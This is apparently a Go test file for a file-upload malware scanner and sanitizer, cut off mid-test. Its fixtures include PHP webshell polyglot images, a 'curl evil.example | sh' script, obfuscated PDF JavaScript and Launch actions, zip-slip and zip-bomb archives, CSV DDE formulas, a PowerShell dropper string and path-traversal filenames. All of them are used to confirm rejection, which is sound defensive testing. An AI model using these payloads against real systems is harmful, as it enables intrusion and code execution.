package filescan

import (
	"archive/zip"
	"bytes"
	"compress/flate"
	"compress/zlib"
	"context"
	"encoding/ascii85"
	"encoding/binary"
	"errors"
	"fmt"
	"hash/crc32"
	"image"
	"image/color"
	"image/jpeg"
	"image/png"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

const eicarString = `X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`

// --- Fixture builders ---

func makeCleanJPEG(t *testing.T, w, h int, comComment string) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			img.Set(x, y, color.RGBA{R: uint8((x * 37) % 256), G: uint8((y * 53) % 256), B: 180, A: 255})
		}
	}
	var buf bytes.Buffer
	if err := jpeg.Encode(&buf, img, &jpeg.Options{Quality: 90}); err != nil {
		t.Fatalf("jpeg.Encode: %v", err)
	}
	raw := buf.Bytes()
	if comComment == "" {
		return raw
	}
	// Inject a JPEG COM (0xFF 0xFE) segment right after SOI (0xFF 0xD8).
	com := []byte(comComment)
	segLen := len(com) + 2
	var out bytes.Buffer
	out.Write(raw[:2])
	out.Write([]byte{0xFF, 0xFE, byte(segLen >> 8), byte(segLen)})
	out.Write(com)
	out.Write(raw[2:])
	return out.Bytes()
}

func makeCleanPNG(t *testing.T, w, h int, textChunk string) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			img.Set(x, y, color.RGBA{R: 40, G: uint8((x * 19) % 256), B: uint8((y * 29) % 256), A: 255})
		}
	}
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		t.Fatalf("png.Encode: %v", err)
	}
	raw := buf.Bytes()
	if textChunk == "" {
		return raw
	}
	// Inject a tEXt chunk before IEND (12 bytes at end of standard PNG).
	payload := append([]byte("Comment\x00"), []byte(textChunk)...)
	chunk := makePNGChunk("tEXt", payload)
	iendIdx := bytes.LastIndex(raw, []byte("IEND")) - 4
	var out bytes.Buffer
	out.Write(raw[:iendIdx])
	out.Write(chunk)
	out.Write(raw[iendIdx:])
	return out.Bytes()
}

func makePNGChunk(chunkType string, data []byte) []byte {
	var buf bytes.Buffer
	_ = binary.Write(&buf, binary.BigEndian, uint32(len(data)))
	buf.WriteString(chunkType)
	buf.Write(data)
	crc := crc32.NewIEEE()
	_, _ = crc.Write([]byte(chunkType))
	_, _ = crc.Write(data)
	_ = binary.Write(&buf, binary.BigEndian, crc.Sum32())
	return buf.Bytes()
}

func makeOversizedPNGHeader(w, h uint32) []byte {
	var buf bytes.Buffer
	buf.Write([]byte{0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n'})
	var ihdr [13]byte
	binary.BigEndian.PutUint32(ihdr[0:4], w)
	binary.BigEndian.PutUint32(ihdr[4:8], h)
	ihdr[8] = 8 // bit depth
	ihdr[9] = 2 // RGB
	buf.Write(makePNGChunk("IHDR", ihdr[:]))
	buf.Write(makePNGChunk("IEND", nil))
	return buf.Bytes()
}

func makeMedicalScanPNG(t *testing.T) []byte {
	t.Helper()
	// Grayscale gradient with >6 distinct dark/mid-gray luminance bands and <50% paper,
	// matching phiguard.LooksMedicalScan.
	const w, h = 128, 128
	img := image.NewGray(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			// Spread luminance across 20..190 (dark/mid-gray, 0% near-white paper)
			v := uint8(20 + ((x+y)*170)/(w+h))
			img.SetGray(x, y, color.Gray{Y: v})
		}
	}
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		t.Fatalf("png.Encode medical: %v", err)
	}
	return buf.Bytes()
}

func makeMinimalPE() []byte {
	b := make([]byte, 128)
	b[0], b[1] = 'M', 'Z'
	binary.LittleEndian.PutUint32(b[0x3c:0x40], 0x40)
	copy(b[0x40:], []byte{'P', 'E', 0x00, 0x00})
	return b
}

func makeMinimalPDF(body string) []byte {
	return []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog " + body + " >>\nendobj\n%%EOF\n")
}

func makeZip(t *testing.T, entries map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, data := range entries {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatalf("zip.Create(%q): %v", name, err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatalf("zip write %q: %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zip.Close: %v", err)
	}
	return buf.Bytes()
}

func makeCleanDOCX(t *testing.T, extra map[string][]byte) []byte {
	t.Helper()
	entries := map[string][]byte{
		"[Content_Types].xml": []byte(`<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>`),
		"word/document.xml":   []byte(`<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>ใบสั่งซื้อสินค้า คำอธิบาย</w:t></w:r></w:p></w:body></w:document>`),
	}
	for k, v := range extra {
		entries[k] = v
	}
	return makeZip(t, entries)
}

// --- Tests ---

func TestEICARBlocked(t *testing.T) {
	ctx := context.Background()

	t.Run("raw txt", func(t *testing.T) {
		_, err := ScanAndSanitize(ctx, []byte(eicarString), Options{Filename: "test.txt", DeclaredMIME: "text/plain"})
		if !errors.Is(err, ErrBlockedMalwareSignature) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedMalwareSignature)
		}
	})

	t.Run("embedded in pdf", func(t *testing.T) {
		pdf := makeMinimalPDF("/Info (" + eicarString + ")")
		_, err := ScanAndSanitize(ctx, pdf, Options{Filename: "invoice.pdf", DeclaredMIME: "application/pdf"})
		if !errors.Is(err, ErrBlockedMalwareSignature) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedMalwareSignature)
		}
	})

	t.Run("embedded compressed in zip", func(t *testing.T) {
		z := makeZip(t, map[string][]byte{"readme.txt": []byte(eicarString)})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "bundle.zip", DeclaredMIME: "application/zip"})
		if !errors.Is(err, ErrBlockedMalwareSignature) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedMalwareSignature)
		}
	})
}

func TestExecutablesDisguisedBlocked(t *testing.T) {
	ctx := context.Background()
	cases := []struct {
		name string
		raw  []byte
		file string
		mime string
	}{
		{"ELF as photo.jpg", append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, make([]byte, 32)...), "photo.jpg", "image/jpeg"},
		{"Mach-O 64 LE as photo.jpg", append([]byte{0xCF, 0xFA, 0xED, 0xFE}, make([]byte, 32)...), "photo.jpg", "image/jpeg"},
		{"Mach-O 32 BE as report.pdf", append([]byte{0xFE, 0xED, 0xFA, 0xCE}, make([]byte, 32)...), "report.pdf", "application/pdf"},
		{"Mach-O Fat as report.pdf", append([]byte{0xCA, 0xFE, 0xBA, 0xBE}, make([]byte, 32)...), "report.pdf", "application/pdf"},
		{"PE as photo.jpg", makeMinimalPE(), "photo.jpg", "image/jpeg"},
		{"PE as report.pdf", makeMinimalPE(), "report.pdf", "application/pdf"},
		{"Shebang script as notes.txt", []byte("#!/bin/sh\ncurl evil.example | sh\n"), "notes.txt", "text/plain"},
		{"Blocked .exe extension", []byte("plain text"), "setup.exe", "application/octet-stream"},
		{"Blocked .ps1 extension", []byte("Write-Host hi"), "run.ps1", "text/plain"},
		{"Blocked .js extension", []byte("console.log(1)"), "app.js", "application/javascript"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := ScanAndSanitize(ctx, tc.raw, Options{Filename: tc.file, DeclaredMIME: tc.mime})
			if !errors.Is(err, ErrBlockedExecutable) {
				t.Fatalf("got err=%v, want %v", err, ErrBlockedExecutable)
			}
		})
	}
}

func TestPolyglotImagesBlocked(t *testing.T) {
	ctx := context.Background()
	baseJPG := makeCleanJPEG(t, 32, 32, "")
	basePNG := makeCleanPNG(t, 32, 32, "")

	cases := []struct {
		name string
		raw  []byte
		file string
		mime string
	}{
		{"JPEG + php", append(append([]byte(nil), baseJPG...), []byte("<?php system($_GET['c']); ?>")...), "avatar.jpg", "image/jpeg"},
		{"JPEG + ELF", append(append([]byte(nil), baseJPG...), []byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}...), "avatar.jpg", "image/jpeg"},
		{"JPEG + ZIP", append(append([]byte(nil), baseJPG...), []byte{'P', 'K', 0x03, 0x04, 0x14, 0x00}...), "avatar.jpg", "image/jpeg"},
		{"JPEG + script", append(append([]byte(nil), baseJPG...), []byte("<script>alert(1)</script>")...), "avatar.jpg", "image/jpeg"},
		{"PNG + php", append(append([]byte(nil), basePNG...), []byte("<?php echo 1; ?>")...), "logo.png", "image/png"},
		{"PNG + shebang", append(append([]byte(nil), basePNG...), []byte("#!/bin/bash\nid\n")...), "logo.png", "image/png"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := ScanAndSanitize(ctx, tc.raw, Options{Filename: tc.file, DeclaredMIME: tc.mime})
			if !errors.Is(err, ErrBlockedPolyglot) {
				t.Fatalf("got err=%v, want %v", err, ErrBlockedPolyglot)
			}
		})
	}
}

func TestPDFStreamInspection(t *testing.T) {
	deflate := func(text string, raw bool) string {
		var b bytes.Buffer
		if raw {
			w, _ := flate.NewWriter(&b, flate.DefaultCompression)
			w.Write([]byte(text))
			w.Close()
		} else {
			z := zlib.NewWriter(&b)
			z.Write([]byte(text))
			z.Close()
		}
		return b.String()
	}
	hex := func(s string) string { return fmt.Sprintf("%x>", s) }
	a85 := func(s string) string {
		buf := make([]byte, ascii85.MaxEncodedLen(len(s)))
		n := ascii85.Encode(buf, []byte(s))
		return string(buf[:n]) + "~>"
	}
	const active = "9 0 << /Open#41ction /Java#53cript >>"
	const benign = "BT (supplier) Tj ET"
	const obj = "/Type /ObjStm /N 1 /First 4 "
	z := deflate(benign, false)
	for _, tc := range []struct {
		name, dict, body string
		clean            bool
	}{
		{"raw object", obj, active, false},
		{"hex object", obj + "/Filter /ASCIIHexDecode", hex(active), false},
		{"name value before filter", "/Label /Subtype /Filter /ASCIIHexDecode", hex(active), false},
		{"comment and nested decode params", "/DecodeParms << /Columns 8 >> /Filter % filter\n /ASCIIHexDecode", hex(active), false},
		{"ascii85 object", obj + "/Filter /ASCII85Decode", a85(active), false},
		{"ordinary flate", "/Filter /FlateDecode", deflate(active, false), false},
		{"raw deflate", "/Filter /FlateDecode", deflate(active, true), false},
		{"chain", "/Filt#65r [/ASCIIHexDecode /Flate#44ecode]", hex(deflate(active, false)), false},
		{"truncated", "/Filter /FlateDecode", z[:len(z)-2], false},
		{"bad checksum", "/Filter /FlateDecode", z[:len(z)-1] + string([]byte{z[len(z)-1] ^ 1}), false},
		{"corrupt", "/Filter /FlateDecode", "broken", false},
		{"empty", "/Filter /FlateDecode", "", false},
		{"invalid hex", "/Filter /ASCIIHexDecode", "0g>", false},
		{"invalid ascii85", "/Filter /ASCII85Decode", "x~>", false},
		{"opaque", obj + "/Filter /LZWDecode", "opaque", false},
		{"crypt", obj + "/Filter /Crypt", "opaque", false},
		{"jbig", "/Filter /JBIG2Decode", "opaque", false},
		{"run length", "/Filter /RunLengthDecode", "opaque", false},
		{"unknown", "/Filter [/Other]", "opaque", false},
		{"indirect", "/Filter 42 0 R", "opaque", false},
		{"spoofed image", obj + "/Subtype /Image /Filter /DCTDecode", "opaque", false},
		{"non-image", "/Type /Image /Filter /DCTDecode", "opaque", false},
		{"ambiguous subtype", "/Subtype /Form /Subtype /Image /Filter /DCTDecode", "opaque", false},
		{"nested image", "/Params << /Subtype /Image >> /Filter /JPXDecode", "opaque", false},
		{"image raw names", "/Subtype /Image /Filter /DCTDecode", "/#4a#53", false},
		{"plain", "", benign, true},
		{"zlib", "/Filter /FlateDecode", z, true},
		{"raw deflate benign", "/Filter /FlateDecode", deflate(benign, true), true},
		{"chained benign", "/Filter [/ASCIIHexDecode /FlateDecode]", hex(z), true},
		{"ascii85 benign", "/Filter /ASCII85Decode", a85(benign), true},
		{"jpeg", "/Type /XObject /Subtype /Image /Filter /DCTDecode", "opaque", true},
		{"jpeg2000", "/Subtype /Image /Filter /JPXDecode", "opaque", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			pdf := fmt.Sprintf("%%PDF-1.7\n1 0 obj << /Length %d >>\nstream\n%s\nendstream\nendobj\n2 0 obj << %s /Length %d >>\nstream\n%s\nendstream\nendobj\n%%%%EOF\n", len(benign), benign, tc.dict, len(tc.body), tc.body)
			res, err := ScanAndSanitize(t.Context(), []byte(pdf), Options{Filename: "report.pdf"})
			if tc.clean {
				if err != nil || res.Sanitized || string(res.CleanBytes) != pdf {
					t.Fatalf("expected unchanged PDF, got %v", err)
				}
			} else if !errors.Is(err, ErrBlockedPDFActiveContent) {
				t.Fatalf("expected PDF rejection, got %v", err)
			}
		})
	}
	t.Run("raw stream ends at last byte of name", func(t *testing.T) {
		pdf := []byte("%PDF-1.7\n1 0 obj << /Length 3 >>\nstream\n/JSendstream\nendobj\n%%EOF\n")
		if _, err := ScanAndSanitize(t.Context(), pdf, Options{Filename: "report.pdf"}); !errors.Is(err, ErrBlockedPDFActiveContent) {
			t.Fatalf("expected PDF rejection, got %v", err)
		}
	})
}

func TestMaliciousPDFBlocked(t *testing.T) {
	ctx := context.Background()

	// Build a PDF with an EmbeddedFile containing an ELF binary inside a FlateDecode stream.
	var zbuf bytes.Buffer
	zw := zlib.NewWriter(&zbuf)
	_, _ = zw.Write(append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, make([]byte, 32)...))
	_ = zw.Close()
	embeddedELF := append([]byte("%PDF-1.7\n1 0 obj\n<< /Type /EmbeddedFile /Filter /FlateDecode >>\nstream\n"), zbuf.Bytes()...)
	embeddedELF = append(embeddedELF, []byte("\nendstream\nendobj\n%%EOF\n")...)

	cases := []struct {
		name string
		raw  []byte
	}{
		{"JavaScript", makeMinimalPDF("/Names << /JavaScript 2 0 R >>")},
		{"JS shorthand", makeMinimalPDF("/S /JS /JS (app.alert(1))")},
		{"Hex-obfuscated Java#53cript", makeMinimalPDF("/Names << /Java#53cript 2 0 R >>")},
		{"Hex-obfuscated #4a#53", makeMinimalPDF("/S /#4a#53")},
		{"Launch action", makeMinimalPDF("/S /Launch /F (cmd.exe)")},
		{"OpenAction", makeMinimalPDF("/OpenAction 2 0 R")},
		{"Additional Actions AA", makeMinimalPDF("/AA << /O 2 0 R >>")},
		{"XFA", makeMinimalPDF("/AcroForm << /XFA 3 0 R >>")},
		{"RichMedia", makeMinimalPDF("/Subtype /RichMedia")},
		{"URI including HTTPS", makeMinimalPDF("/S /URI /URI (https://example.com)")},
		{"EmbeddedFile", makeMinimalPDF("/Embedded#46ile")},
		{"SubmitForm", makeMinimalPDF("/Sub#6DitForm")},
		{"GoToR", makeMinimalPDF("/GoTo#52")},
		{"GoToE", makeMinimalPDF("/GoTo#45")},
		{"ImportData", makeMinimalPDF("/Import#44ata")},
		{"URI javascript", makeMinimalPDF("/S /URI /URI (javascript:alert(1))")},
		{"URI hex javascript", makeMinimalPDF("/S /URI /URI <6a6176617363726970743a616c657274283129>")},
		{"EmbeddedFile ELF", embeddedELF},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := ScanAndSanitize(ctx, tc.raw, Options{Filename: "contract.pdf", DeclaredMIME: "application/pdf"})
			if !errors.Is(err, ErrBlockedPDFActiveContent) {
				t.Fatalf("got err=%v, want %v", err, ErrBlockedPDFActiveContent)
			}
		})
	}
}

func TestArchiveAttacksBlocked(t *testing.T) {
	ctx := context.Background()

	t.Run("Zip Slip traversal", func(t *testing.T) {
		z := makeCleanDOCX(t, map[string][]byte{"../evil.txt": []byte("pwned")})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "report.docx"})
		if !errors.Is(err, ErrBlockedArchiveBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedArchiveBomb)
		}
	})

	t.Run("Zip Bomb high compression ratio", func(t *testing.T) {
		// 2 MiB of zeros compresses to ~2 KiB (>1000:1 ratio, >1 MiB entry).
		zeros := make([]byte, 2<<20)
		z := makeCleanDOCX(t, map[string][]byte{"word/media/bomb.txt": zeros})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "bomb.docx"})
		if !errors.Is(err, ErrBlockedArchiveBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedArchiveBomb)
		}
	})

	t.Run("Zip Bomb too many entries", func(t *testing.T) {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		for i := 0; i < 1005; i++ {
			w, _ := zw.Create("f/" + strings.Repeat("x", 1) + "_" + string(rune('a'+(i%26))) + "_" + string(rune('a'+((i/26)%26))) + "_" + string(rune('a'+((i/676)%26))))
			_, _ = w.Write([]byte("1"))
		}
		_ = zw.Close()
		_, err := ScanAndSanitize(ctx, buf.Bytes(), Options{Filename: "many.docx"})
		if !errors.Is(err, ErrBlockedArchiveBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedArchiveBomb)
		}
	})

	t.Run("Encrypted ZIP entry", func(t *testing.T) {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		fh := &zip.FileHeader{Name: "secret.txt", Method: zip.Store, Flags: 0x0001}
		w, err := zw.CreateRaw(fh)
		if err != nil {
			t.Fatalf("CreateRaw: %v", err)
		}
		_, _ = w.Write([]byte("ciphertext"))
		_ = zw.Close()
		_, err = ScanAndSanitize(ctx, buf.Bytes(), Options{Filename: "locked.docx"})
		if !errors.Is(err, ErrBlockedArchiveBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedArchiveBomb)
		}
	})

	t.Run("DOCX with VBA macro", func(t *testing.T) {
		z := makeCleanDOCX(t, map[string][]byte{"word/vbaProject.bin": []byte("OLE2VBA")})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "invoice.docx"})
		if !errors.Is(err, ErrBlockedOfficeMacro) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedOfficeMacro)
		}
	})

	t.Run("Blocked .docm extension", func(t *testing.T) {
		z := makeCleanDOCX(t, nil)
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "macro.docm"})
		if !errors.Is(err, ErrBlockedOfficeMacro) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedOfficeMacro)
		}
	})

	t.Run("Hidden executable inside DOCX", func(t *testing.T) {
		z := makeCleanDOCX(t, map[string][]byte{"word/media/payload.dat": makeMinimalPE()})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "sneaky.docx"})
		if !errors.Is(err, ErrBlockedExecutable) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedExecutable)
		}
	})

	t.Run("Plain generic ZIP rejected by allowlist", func(t *testing.T) {
		z := makeZip(t, map[string][]byte{"hello.txt": []byte("hello world")})
		_, err := ScanAndSanitize(ctx, z, Options{Filename: "archive.zip"})
		if !errors.Is(err, ErrUnsupportedType) {
			t.Fatalf("got err=%v, want %v", err, ErrUnsupportedType)
		}
	})
}

func TestImageBombAndMedicalScanBlocked(t *testing.T) {
	ctx := context.Background()

	t.Run("Oversized width > 16384", func(t *testing.T) {
		raw := makeOversizedPNGHeader(20000, 100)
		_, err := ScanAndSanitize(ctx, raw, Options{Filename: "wide.png", DeclaredMIME: "image/png"})
		if !errors.Is(err, ErrBlockedImageBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedImageBomb)
		}
	})

	t.Run("Oversized megapixels > 64MP", func(t *testing.T) {
		raw := makeOversizedPNGHeader(10000, 10000) // 100 MP
		_, err := ScanAndSanitize(ctx, raw, Options{Filename: "huge.png", DeclaredMIME: "image/png"})
		if !errors.Is(err, ErrBlockedImageBomb) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedImageBomb)
		}
	})

	t.Run("Medical scan blocked when enabled", func(t *testing.T) {
		raw := makeMedicalScanPNG(t)
		_, err := ScanAndSanitize(ctx, raw, Options{
			Filename:         "scan.png",
			DeclaredMIME:     "image/png",
			CheckMedicalScan: true,
		})
		if !errors.Is(err, ErrBlockedMedicalScan) {
			t.Fatalf("got err=%v, want %v", err, ErrBlockedMedicalScan)
		}
	})

	t.Run("Medical scan allowed when CheckMedicalScan false", func(t *testing.T) {
		raw := makeMedicalScanPNG(t)
		res, err := ScanAndSanitize(ctx, raw, Options{
			Filename:         "gray_chart.png",
			DeclaredMIME:     "image/png",
			CheckMedicalScan: false,
		})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if !res.Sanitized || res.MIME != "image/png" {
			t.Fatalf("unexpected res: %+v", res)
		}
	})
}

func TestHTMLSVGAndCSVDDEBlocked(t *testing.T) {
	ctx := context.Background()

	cases := []struct {
		name string
		raw  string
		file string
		mime string
		want error
	}{
		{"HTML script", "<html><body><script>alert(1)</script></body></html>", "page.html", "text/html", ErrBlockedMalwareSignature},
		{"SVG onload", `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>`, "icon.svg", "image/svg+xml", ErrBlockedMalwareSignature},
		{"Plain HTML unsupported", "<html><body><h1>Hello</h1></body></html>", "page.html", "text/html", ErrUnsupportedType},
		{"Plain SVG unsupported", `<svg xmlns="http://www.w3.org/2000/svg"><circle r="10"/></svg>`, "icon.svg", "image/svg+xml", ErrUnsupportedType},
		{"CSV DDE =cmd|", "name,formula\nalice,=cmd|'/C calc'!A0\n", "export.csv", "text/csv", ErrBlockedMalwareSignature},
		{"CSV DDE +cmd|", "name,formula\nalice,+cmd|'/C calc'!A0\n", "export.csv", "text/csv", ErrBlockedMalwareSignature},
		{"CSV DDE -cmd|", "name,formula\nalice,-cmd|'/C calc'!A0\n", "export.csv", "text/csv", ErrBlockedMalwareSignature},
		{"CSV DDE @SUM*cmd|", "name,formula\nalice,@SUM(1+1)*cmd|'/C calc'!A0\n", "export.csv", "text/csv", ErrBlockedMalwareSignature},
		{"CSV DDEAUTO", "name,formula\nalice,DDEAUTO c:\\windows\\system32\\cmd.exe\n", "export.csv", "text/csv", ErrBlockedMalwareSignature},
		{"Text PHP webshell", "hello <?php system($_GET['x']); ?>", "note.txt", "text/plain", ErrBlockedMalwareSignature},
		{"Text powershell dropper", "run powershell -enc SQBFAFgA", "note.txt", "text/plain", ErrBlockedMalwareSignature},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			_, err := ScanAndSanitize(ctx, []byte(tc.raw), Options{Filename: tc.file, DeclaredMIME: tc.mime})
			if !errors.Is(err, tc.want) {
				t.Fatalf("got err=%v, want %v", err, tc.want)
			}
		})
	}
}

func TestLimitsAndInvalidFilename(t *testing.T) {
	ctx := context.Background()

	t.Run("Too large", func(t *testing.T) {
		_, err := ScanAndSanitize(ctx, bytes.Repeat([]byte("a"), 1024), Options{
			Filename: "big.txt",
			MaxBytes: 512,
		})
		if !errors.Is(err, ErrTooLarge) {
			t.Fatalf("got err=%v, want %v", err, ErrTooLarge)
		}
	})

	for _, badName := range []string{"../secret.txt", "/etc/passwd", "a\\b.txt", "doc\x00.pdf", "line\nbreak.txt", "inv\u202Egpj.txt", ".htaccess"} {
		t.Run("Bad filename "+badName, func(t *testing.T) {
			_, err := ScanAndSanitize(ctx, []byte("hello"), Options{Filename: badName})
			if !errors.Is(err, ErrInvalidFilename) {
				t.Fatalf("filename %q: got err=%v, want %v", badName, err, ErrInvalidFilename)
			}
		})
	}
}

func TestCleanFilesPassAndSanitize(t *testing.T) {
	ctx := context.Background()

	t.Run("Clean JPEG with EXIF/comment stripped", func(t *testing.T) {
		secretComment := "GPS_COORDS_13.7563_100.5018_SECRET_CAMERA_EXIF"
		raw := makeCleanJPEG(t, 48, 32, secretComment)
		if !bytes.Contains(raw, []byte(secretComment)) {
			t.Fatal("test fixture missing comment")
		}
		res, err := ScanAndSanitize(ctx, raw, Options{Filename: "receipt.jpg", DeclaredMIME: "image/jpeg"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.MIME != "image/jpeg" || !res.Sanitized || res.SafeName != "receipt.jpg" || res.Engine != EngineName {
			t.Fatalf("unexpected result: %+v", res)
		}
		if bytes.Contains(res.CleanBytes, []byte(secretComment)) {
			t.Fatal("EXIF/comment was NOT stripped from CleanBytes")
		}
		img, err := jpeg.Decode(bytes.NewReader(res.CleanBytes))
		if err != nil {
			t.Fatalf("re-encoded CleanBytes not valid JPEG: %v", err)
		}
		if img.Bounds().Dx() != 48 || img.Bounds().Dy() != 32 {
			t.Fatalf("unexpected dimensions: %v", img.Bounds())
		}
	})

	t.Run("Clean PNG with tEXt chunk stripped", func(t *testing.T) {
		secret := "PRIVATE_METADATA_CHUNK"
		raw := makeCleanPNG(t, 40, 24, secret)
		res, err := ScanAndSanitize(ctx, raw, Options{Filename: "chart.png", DeclaredMIME: "image/png"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.MIME != "image/png" || !res.Sanitized {
			t.Fatalf("unexpected result: %+v", res)
		}
		if bytes.Contains(res.CleanBytes, []byte(secret)) {
			t.Fatal("PNG metadata chunk was NOT stripped")
		}
		if _, err := png.Decode(bytes.NewReader(res.CleanBytes)); err != nil {
			t.Fatalf("re-encoded CleanBytes not valid PNG: %v", err)
		}
	})

	t.Run("Clean PDF with plain text URL", func(t *testing.T) {
		pdf := makeMinimalPDF("/Title (https://example.com/invoice/123)")
		res, err := ScanAndSanitize(ctx, pdf, Options{Filename: "ใบแจ้งหนี้_คำสั่งซื้อ.pdf", DeclaredMIME: "application/pdf"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.MIME != "application/pdf" || res.Sanitized || !bytes.Equal(res.CleanBytes, pdf) {
			t.Fatalf("unexpected result: %+v", res)
		}
	})

	t.Run("Clean DOCX", func(t *testing.T) {
		docx := makeCleanDOCX(t, nil)
		res, err := ScanAndSanitize(ctx, docx, Options{Filename: "contract.docx"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		const wantMIME = "application/vnd.openxmlformats-officedocument.wordprocessingml.document"
		if res.MIME != wantMIME || res.Sanitized {
			t.Fatalf("got MIME=%q Sanitized=%v, want %q false", res.MIME, res.Sanitized, wantMIME)
		}
	})

	t.Run("Clean Thai UTF-8 TXT and CSV with negative numbers and phone", func(t *testing.T) {
		csvData := []byte("รายการ,จำนวน,ยอดเงิน,เบอร์โทร\nคำสั่งซื้อสินค้า,3,-1500.50,+66812345678\nกำไรสุทธิ,1,4200.00,021234567\n")
		res, err := ScanAndSanitize(ctx, csvData, Options{Filename: "รายงาน_กำไร.csv", DeclaredMIME: "text/csv"})
		if err != nil {
			t.Fatalf("unexpected err on Thai CSV: %v", err)
		}
		if res.MIME != "text/csv" || !bytes.Equal(res.CleanBytes, csvData) {
			t.Fatalf("unexpected result: %+v", res)
		}

		txtData := []byte("บันทึกข้อความ: ตรวจสอบคำสั่งซื้อและใบกำกับภาษีเรียบร้อยแล้ว\n")
		res2, err := ScanAndSanitize(ctx, txtData, Options{Filename: "notes.txt", DeclaredMIME: "text/plain"})
		if err != nil {
			t.Fatalf("unexpected err on Thai TXT: %v", err)
		}
		if res2.MIME != "text/plain" || !bytes.Equal(res2.CleanBytes, txtData) {
			t.Fatalf("unexpected result: %+v", res2)
		}
	})

	t.Run("Clean JSON", func(t *testing.T) {
		raw := []byte(`{"status":"ok","note":"คำอธิบาย"}`)
		res, err := ScanAndSanitize(ctx, raw, Options{Filename: "data.json", DeclaredMIME: "application/json"})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.MIME != "application/json" {
			t.Fatalf("got MIME=%q", res.MIME)
		}
	})
}

func TestTabSeparatedValues(t *testing.T) {
	tab := []byte("รายการ\tจำนวน\nข้าว\t2\n")
	got, err := ScanAndSanitize(t.Context(), tab, Options{Filename: "ของ.TSV"})
	if err != nil || got.MIME != "text/tab-separated-values" || !bytes.Equal(got.CleanBytes, tab) {
		t.Fatalf("expected plain TSV, got %+v, %v", got, err)
	}
	_, err = ScanAndSanitize(t.Context(), []byte("a\t=cmd|' /C test'!A0"), Options{Filename: "unsafe.tsv"})
	if !errors.Is(err, ErrBlockedMalwareSignature) {
		t.Fatalf("expected DDE rejection, got %v", err)
	}
}

func TestClamAVOptionalHook(t *testing.T) {
	ctx := context.Background()

	t.Run("Unavailable binary falls back cleanly", func(t *testing.T) {
		emptyBin := t.TempDir()
		t.Setenv("PATH", emptyBin)
		res, err := ScanAndSanitize(ctx, []byte("hello world"), Options{
			Filename:     "hello.txt",
			EnableClamAV: true,
		})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.Engine != EngineName {
			t.Fatalf("got Engine=%q, want %q", res.Engine, EngineName)
		}
	})

	t.Run("Mock clamscan clean exit 0", func(t *testing.T) {
		binDir := t.TempDir()
		script := filepath.Join(binDir, "clamscan")
		if err := os.WriteFile(script, []byte("#!/bin/sh\ncat >/dev/null\nexit 0\n"), 0o755); err != nil {
			t.Fatalf("write mock clamscan: %v", err)
		}
		t.Setenv("PATH", binDir)
		res, err := ScanAndSanitize(ctx, []byte("hello world"), Options{
			Filename:     "hello.txt",
			EnableClamAV: true,
		})
		if err != nil {
			t.Fatalf("unexpected err: %v", err)
		}
		if res.Engine != EngineName+"+clamav" {
			t.Fatalf("got Engine=%q, want %q", res.Engine, EngineName+"+clamav")
		}
	})

	t.Run("Mock clamscan virus exit 1 fails closed", func(t *testing.T) {
		binDir := t.TempDir()
		script := filepath.Join(binDir, "clamscan")
